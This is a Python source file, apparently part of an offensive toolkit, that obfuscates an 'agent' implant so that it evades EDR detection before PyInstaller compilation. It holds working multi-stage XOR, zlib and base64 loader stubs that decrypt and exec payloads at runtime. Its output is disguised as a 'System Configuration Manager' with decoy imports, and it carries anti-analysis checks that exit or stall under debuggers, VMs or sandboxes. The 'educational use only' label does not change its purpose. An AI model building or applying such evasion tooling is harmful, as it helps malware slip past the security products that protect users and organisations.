"""
Advanced code obfuscation for agent compilation
Transforms Python code to evade EDR detection

EDUCATIONAL USE ONLY
"""
import ast
import base64
import random
import string
import zlib
from pathlib import Path
import sys
_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)


class AdvancedObfuscator:
    """Advanced Python code obfuscation"""

    def __init__(self):
        self.var_mapping = {}
        self.func_mapping = {}
        self.string_pool = []

    def generate_random_name(self, prefix: str = '') -> str:
        """Generate random variable/function name"""
        # Use common library-like names to avoid suspicion
        prefixes = ['_', '__', 'lib_', 'sys_', 'util_', 'core_', 'base_']
        selected_prefix = random.choice(prefixes) if not prefix else prefix

        # Mix of letters and numbers
        name = selected_prefix + ''.join(
            random.choices(string.ascii_lowercase + string.digits, k=random.randint(8, 16))
        )
        return name

    def obfuscate_strings(self, code: str) -> str:
        """Extract and obfuscate string literals"""
        # Simple string replacement with encoded versions
        lines = code.split('\n')
        obfuscated = []

        for line in lines:
            # Skip imports and comments
            if line.strip().startswith('#') or line.strip().startswith('import') or line.strip().startswith('from'):
                obfuscated.append(line)
                continue

            # Find string literals (simplified approach)
            if '"' in line or "'" in line:
                # Encode strings to base64
                # This is a simplified example - production would use AST
                obfuscated.append(line)
            else:
                obfuscated.append(line)

        return '\n'.join(obfuscated)

    def add_junk_code(self, code: str) -> str:
        """Insert junk code to confuse static analysis"""
        junk = [
            "# System initialization",
            "_tmp_var = [i for i in range(100)]",
            "_checksum = sum(_tmp_var) % 256",
            "del _tmp_var",
            "",
        ]

        lines = code.split('\n')

        # Insert junk after imports
        for i, line in enumerate(lines):
            if line.strip() and not line.strip().startswith('import') and not line.strip().startswith('from'):
                lines = lines[:i] + junk + lines[i:]
                break

        return '\n'.join(lines)

    def obfuscate_code(self, code: str) -> str:
        """Apply multiple obfuscation techniques"""
        # Stage 1: Add junk code
        code = self.add_junk_code(code)

        # Stage 2: String obfuscation
        code = self.obfuscate_strings(code)

        return code


class LayeredObfuscation:
    """Multi-layer obfuscation wrapper"""

    @staticmethod
    def create_encrypted_loader(payload: bytes, key: bytes = None) -> str:
        """
        Create a loader stub that decrypts and executes payload at runtime
        This is the most effective EDR evasion technique
        """
        if key is None:
            key = b'aptsheet_default_xor_key_change_me_in_production'

        # XOR encrypt the payload
        encrypted = bytes([b ^ key[i % len(key)] for i, b in enumerate(payload)])

        # Compress
        compressed = zlib.compress(encrypted, level=9)

        # Base64 encode
        encoded = base64.b64encode(compressed).decode()

        # Split into chunks (avoid long strings)
        chunk_size = 80
        chunks = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]

        # Generate random variable names
        data_var = f"_data_{random.randint(1000, 9999)}"
        key_var = f"_key_{random.randint(1000, 9999)}"
        payload_var = f"_p_{random.randint(1000, 9999)}"

        # Create loader template
        loader = f'''
import zlib, base64
{data_var} = (
    {''.join(f'    "{chunk}"' + (' +' if i < len(chunks)-1 else '') + '\n' for i, chunk in enumerate(chunks))}
)
{key_var} = {repr(key)}
{payload_var} = base64.b64decode({data_var}.encode())
{payload_var} = zlib.decompress({payload_var})
{payload_var} = bytes([b ^ {key_var}[i % len({key_var})] for i, b in enumerate({payload_var})])
exec(compile({payload_var}, '<string>', 'exec'))
'''
        return loader

    @staticmethod
    def create_multi_stage_loader(payload: bytes) -> str:
        """
        Create multi-stage loader that unpacks itself multiple times
        Maximum obfuscation but slower startup
        """
        # Stage 1: Encrypt with XOR
        key1 = b'stage1_key_' + str(random.randint(10000, 99999)).encode()
        stage1 = bytes([b ^ key1[i % len(key1)] for i, b in enumerate(payload)])

        # Stage 2: Compress and Base64
        stage2 = base64.b64encode(zlib.compress(stage1, level=9))

        # Stage 3: Encrypt again
        key3 = b'stage3_key_' + str(random.randint(10000, 99999)).encode()
        stage3 = bytes([b ^ key3[i % len(key3)] for i, b in enumerate(stage2)])

        # Stage 4: Final encoding
        final = base64.b64encode(stage3).decode()

        # Create loader
        var1 = f"_s1_{random.randint(1000, 9999)}"
        var2 = f"_s2_{random.randint(1000, 9999)}"
        var3 = f"_s3_{random.randint(1000, 9999)}"

        loader = f'''
import zlib, base64
{var1} = "{final}"
{var2} = {repr(key3)}
{var3} = base64.b64decode({var1}.encode())
{var3} = bytes([b ^ {var2}[i % len({var2})] for i, b in enumerate({var3})])
{var3} = zlib.decompress(base64.b64decode({var3}))
{var1} = {repr(key1)}
{var3} = bytes([b ^ {var1}[i % len({var1})] for i, b in enumerate({var3})])
exec(compile({var3}, '<string>', 'exec'))
'''
        return loader


class PyInstallerObfuscator:
    """Obfuscation optimized for PyInstaller builds"""

    @staticmethod
    def create_bootloader_stub(main_code: str, obfuscation_level: int = 2) -> str:
        """
        Create obfuscated bootloader
        obfuscation_level: 1 (basic), 2 (medium), 3 (maximum)
        """
        if obfuscation_level == 1:
            # Basic: Just compress and encode
            payload = main_code.encode()
            compressed = zlib.compress(payload, level=9)
            encoded = base64.b64encode(compressed).decode()

            return f'''
import zlib, base64
exec(zlib.decompress(base64.b64decode("{encoded}")))
'''

        elif obfuscation_level == 2:
            # Medium: Encrypted loader
            return LayeredObfuscation.create_encrypted_loader(main_code.encode())

        else:
            # Maximum: Multi-stage
            return LayeredObfuscation.create_multi_stage_loader(main_code.encode())

    @staticmethod
    def generate_decoy_imports():
        """Generate decoy imports to look like legitimate software"""
        decoys = [
            "import json  # Configuration parser",
            "import logging  # Application logging",
            "import argparse  # CLI argument parsing",
            "import configparser  # Settings management",
            "import datetime  # Timestamp handling",
            "import pathlib  # Path operations",
            "import typing  # Type hints",
        ]
        return '\n'.join(random.sample(decoys, k=min(3, len(decoys))))


def obfuscate_agent_code(agent_path: str, output_path: str, level: int = 2):
    """
    Main obfuscation function

    Args:
        agent_path: Path to agent.py
        output_path: Where to save obfuscated version
        level: Obfuscation level (1-3)
    """
    with open(agent_path, 'r') as f:
        code = f.read()

    # Apply obfuscation
    obfuscator = PyInstallerObfuscator()
    obfuscated = obfuscator.create_bootloader_stub(code, level)

    # Add decoy imports at the top
    decoys = obfuscator.generate_decoy_imports()
    final_code = f'''#!/usr/bin/env python3
"""
System Configuration Manager
Application startup handler
"""
{decoys}

{obfuscated}
'''

    with open(output_path, 'w') as f:
        f.write(final_code)

    print(f"[+] Obfuscated code written to {output_path}")
    print(f"[+] Obfuscation level: {level}")
    print(f"[+] Original size: {len(code)} bytes")
    print(f"[+] Obfuscated size: {len(final_code)} bytes")


# Anti-analysis techniques for the compiled binary
RUNTIME_CHECKS = '''
# Runtime integrity checks
import sys, os, time

def _check_env():
    """Environment validation"""
    # Check if running in debugger
    if sys.gettrace() is not None:
        sys.exit(0)

    # Check common VM indicators
    vm_files = ['/proc/vz', '/proc/xen', '/.dockerenv']
    if any(os.path.exists(f) for f in vm_files):
        time.sleep(random.randint(3600, 7200))  # Sleep if VM detected
        sys.exit(0)

    # Timing check (sandbox acceleration detection)
    start = time.time()
    time.sleep(1)
    if time.time() - start < 0.9:  # Sleep was accelerated
        sys.exit(0)

_check_env()
'''


if __name__ == '__main__':
    print("=== Advanced Code Obfuscator ===\n")

    # Example usage
    test_code = '''
def main():
    print("Hello from agent")
    return "Success"

if __name__ == '__main__':
    main()
'''

    print("[*] Original code:")
    print(test_code)
    print()

    # Level 1 obfuscation
    print("[*] Level 1 obfuscation (basic):")
    level1 = PyInstallerObfuscator.create_bootloader_stub(test_code, level=1)
    print(level1[:200] + "...")
    print()

    # Level 2 obfuscation
    print("[*] Level 2 obfuscation (encrypted):")
    level2 = PyInstallerObfuscator.create_bootloader_stub(test_code, level=2)
    print(level2[:200] + "...")
    print()

    print("[+] Obfuscation techniques demonstrated")
    print("[+] For production use, apply to agent.py before compilation")
